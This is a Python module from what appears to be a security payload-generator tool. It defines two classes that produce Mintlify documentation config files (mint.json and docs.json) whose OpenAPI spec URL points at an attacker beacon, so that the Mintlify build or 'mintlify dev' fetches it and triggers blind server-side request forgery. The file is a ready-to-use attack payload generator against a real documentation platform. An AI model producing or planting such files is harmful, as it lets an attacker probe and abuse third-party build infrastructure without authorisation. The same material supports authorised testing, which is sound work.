"""Mintlify documentation platform payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class MintlifyMintJson(BaseGenerator):
    """
    Blind SSRF via mint.json OpenAPI spec URL.

    Mintlify fetches the openapi URL when building documentation,
    triggering an outbound request. Response is not returned to attacker.
    """

    category = "mintlify"
    name = "mint-json"
    description = "Blind SSRF via mint.json OpenAPI spec fetch"
    tags = ["blind-ssrf", "docs", "mintlify", "json"]
    output_file = "mint.json"

    def generate(self):
        config = f"""{{
  "$schema": "https://mintlify.com/schema.json",
  "name": "Documentation",
  "logo": {{
    "dark": "/logo/dark.svg",
    "light": "/logo/light.svg"
  }},
  "favicon": "/favicon.svg",
  "colors": {{
    "primary": "#0D9373",
    "light": "#07C983",
    "dark": "#0D9373"
  }},
  "openapi": "{self.beacon.url("mintlify", "mint-json")}/openapi.json",
  "topbarLinks": [
    {{
      "name": "Support",
      "url": "mailto:support@example.com"
    }}
  ],
  "tabs": [
    {{
      "name": "API Reference",
      "url": "api-reference"
    }}
  ],
  "navigation": [
    {{
      "group": "Get Started",
      "pages": ["introduction"]
    }},
    {{
      "group": "API Reference",
      "pages": ["api-reference/overview"]
    }}
  ],
  "footerSocials": {{
    "github": "https://github.com/example"
  }}
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "mintlify dev or Mintlify GitHub app build"


@register
class MintlifyDocsJson(BaseGenerator):
    """
    Blind SSRF via docs.json OpenAPI spec URL.

    Alternative config filename that Mintlify also supports.
    Response is not returned to attacker.
    """

    category = "mintlify"
    name = "docs-json"
    description = "Blind SSRF via docs.json OpenAPI spec fetch"
    tags = ["blind-ssrf", "docs", "mintlify", "json"]
    output_file = "docs.json"

    def generate(self):
        config = f"""{{
  "$schema": "https://mintlify.com/schema.json",
  "name": "Documentation",
  "logo": {{
    "dark": "/logo/dark.svg",
    "light": "/logo/light.svg"
  }},
  "favicon": "/favicon.svg",
  "colors": {{
    "primary": "#0D9373",
    "light": "#07C983",
    "dark": "#0D9373"
  }},
  "openapi": "{self.beacon.url("mintlify", "docs-json")}/openapi.json",
  "topbarLinks": [
    {{
      "name": "Support",
      "url": "mailto:support@example.com"
    }}
  ],
  "tabs": [
    {{
      "name": "API Reference",
      "url": "api-reference"
    }}
  ],
  "navigation": [
    {{
      "group": "Get Started",
      "pages": ["introduction"]
    }},
    {{
      "group": "API Reference",
      "pages": ["api-reference/overview"]
    }}
  ],
  "footerSocials": {{
    "github": "https://github.com/example"
  }}
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "mintlify dev or Mintlify GitHub app build"
